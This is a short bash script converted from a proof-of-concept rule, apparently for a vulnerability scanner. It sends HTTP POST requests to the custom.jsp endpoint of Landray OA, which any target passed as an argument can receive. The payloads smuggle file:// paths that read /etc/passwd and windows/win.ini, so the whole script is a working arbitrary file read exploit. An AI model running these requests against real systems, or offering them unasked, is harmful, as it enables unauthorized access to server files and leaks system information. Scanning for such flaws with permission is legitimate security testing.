#!/bin/bash
# Converted from pocs\landray-oa-custom-jsp-fileread.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe POST "$1/sys/ui/extend/varkind/custom.jsp" "var={\"body\":{\"file\":\"file:///etc/passwd\"}}"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe POST "$1/sys/ui/extend/varkind/custom.jsp" "var={\"body\":{\"file\":\"file:///c://windows/win.ini\"}}"
